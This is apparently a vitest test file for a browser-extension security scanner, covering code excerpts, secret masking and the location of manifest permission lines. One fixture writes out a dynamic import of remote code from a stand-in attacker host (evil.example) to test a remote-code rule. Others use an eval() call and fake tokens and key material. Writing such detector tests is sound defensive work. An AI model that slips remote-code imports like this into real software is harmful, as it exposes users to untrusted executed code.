import { strToU8 } from 'fflate';
import { describe, expect, it } from 'vitest';
import { analyseCode } from './code';
import { Evidence, excerptAt, lineOf, manifestSpot, mask, MAX_EXCERPTS, readableManifest } from './excerpt';

const run = (scripts: Record<string, string>) => analyseCode(new Map(Object.entries(scripts).map(([k, v]) => [k, strToU8(v)])), []);

describe('excerpts', () => {
  it('keeps eight lines either side and names the line', () => {
    const source = Array.from({ length: 40 }, (_, i) => `line${i + 1}`).join('\r\n');
    const e = excerptAt('a.js', source, source.indexOf('line20'), source.indexOf('line20') + 4);
    expect(e).toMatchObject({ path: 'a.js', from: 12, hit: 20 });
    expect(e.lines).toEqual(Array.from({ length: 17 }, (_, i) => `line${i + 12}`));
    expect(excerptAt('a.js', '\nx()', 1, 4)).toMatchObject({ from: 1, hit: 2, lines: ['', 'x()'] });
    expect(excerptAt('a.js', 'x()', 0, 3)).toMatchObject({ from: 1, hit: 1, lines: ['x()'] });
  });

  it('counts lines the same from any place in any file', () => {
    for (const source of ['', '\n', 'a', 'a\n\nb\r\n', '\n\n\n', `${'ab\n'.repeat(50)}c`]) {
      for (let at = 0; at <= source.length; at++) expect(lineOf(source, at)).toBe(source.slice(0, at).split('\n').length);
    }
  });

  it('keeps only the part of a minified line around the finding', () => {
    const source = `${'a();'.repeat(500)}eval(x);${'b();'.repeat(500)}`;
    const [part] = run({ 'a.js': source }).seen.all()['built-code'] ?? [];
    expect(part?.lines[0]?.length).toBeLessThan(400);
    expect(part?.lines[0]?.slice(...(part.mark ?? []))).toBe('eval(x)');
  });

  it('cuts a long neighbour', () => {
    expect(excerptAt('a.js', `${'x'.repeat(5000)}\neval(y)`, 5001, 5008).lines[0]).toHaveLength(241);
  });

  it('keeps a few places for each rule, and each line once', () => {
    const seen = new Evidence();
    for (const at of [0, 1, 4, 8, 12, 16]) seen.add('r', 'a.js', 'aaa\nbbb\nccc\nddd\neee', at);
    expect(seen.all().r?.map((e) => e.hit)).toEqual([1, 2, 3]);
    expect(seen.all().r).toHaveLength(MAX_EXCERPTS);
    seen.add('none', 'a.js', 'x', -1);
    expect(seen.all().none).toBeUndefined();
  });

  it('shows the lines behind hard fails', () => {
    const seen = run({ 'a.js': 'import("https://evil.example/x.js")' }).seen.all();
    expect(seen['remote-code']?.[0]?.lines).toEqual(['import("https://evil.example/x.js")']);
  });
});

describe('masking', () => {
  // Built from parts so no scanner takes this file for a leak.
  const token = `gh${'p_'}${'aB3'.repeat(12)}`;
  const body = 'MIIEvQIBADANBgkqhkiG9w0BAQEFAASCBKcwggSj';

  it('hides a live key in the lines of a finding', () => {
    const { seen, code } = run({ 'a.js': `const t = "${token}";\neval(t);` });
    expect(code.findings().map((f) => f.rule)).toEqual(['built-code', 'secret']);
    expect(JSON.stringify(seen.all())).not.toContain(token.slice(0, 12));
    expect(seen.all().secret?.[0]?.lines[0]).toHaveLength(`const t = "${token}";`.length);
  });

  it('hides a key that the edge of an excerpt cuts in two', () => {
    const source = `${'a();'.repeat(200)}k="${token}";${'b();'.repeat(35)}eval(x);${'c();'.repeat(200)}`;
    const shown = JSON.stringify(run({ 'a.js': source }).seen.all()['built-code']);
    expect(shown).toContain('eval(x)');
    for (let i = 6; i < token.length - 6; i++) expect(shown).not.toContain(token.slice(i, i + 6));
  });

  it('hides every line of a private key and leaves code alone', () => {
    const key = `-----BEGIN ${'PRIVATE'} KEY-----\n${body}\n${body}\n-----END PRIVATE KEY-----`;
    expect(mask(key)).not.toContain(body.slice(4, 14));
    expect(mask(key)).toHaveLength(key.length);
    // The later lines alone, as when the first is out of sight.
    expect(mask(`${body}\n${body}`)).not.toContain(body.slice(4, 14));
    const code = 'chrome.webRequest.onHeadersReceived.addListener(handler, { urls: ["https://example.com/assets/scripts/index"] });';
    expect(mask(code)).toBe(code);
  });
});

describe('manifest lines', () => {
  const manifest = JSON.stringify(
    {
      manifest_version: 2,
      commands: { tabs: { description: 'tabs' } },
      permissions: ['storage', 'tabs', 'https://a.example/*'],
      optional_permissions: ['history'],
      content_scripts: [{ matches: ['https://b.example/*'], js: ['a.js'] }, { matches: ['*://*/*'], js: ['b.js'] }],
      web_accessible_resources: ['x'],
    },
    null,
    2,
  );
  const lineAt = (rule: string): string | null => {
    const at = manifestSpot(manifest, rule);
    return at < 0 ? null : (manifest.slice(manifest.lastIndexOf('\n', at) + 1).split('\n')[0]?.trim() ?? null);
  };

  it('finds the line that asks for each thing', () => {
    expect(lineAt('perm:tabs')).toBe('"tabs",');
    expect(manifestSpot(manifest, 'perm:tabs')).toBeGreaterThan(manifest.indexOf('"permissions"'));
    expect(lineAt('perm:history:optional')).toBe('"history"');
    expect(lineAt('host:all')).toBe('"*://*/*"');
    expect(lineAt('host:some')).toBe('"https://a.example/*"');
    expect(lineAt('mv2')).toBe('"manifest_version": 2,');
    expect(lineAt('perm:cookies')).toBeNull();
    expect(lineAt('built-code')).toBeNull();
  });

  it('lays out a packed manifest', () => {
    expect(readableManifest('{"a":1}', { a: 1 })).toBe('{\n  "a": 1\n}');
    expect(readableManifest(manifest, {})).toBe(manifest);
  });
});
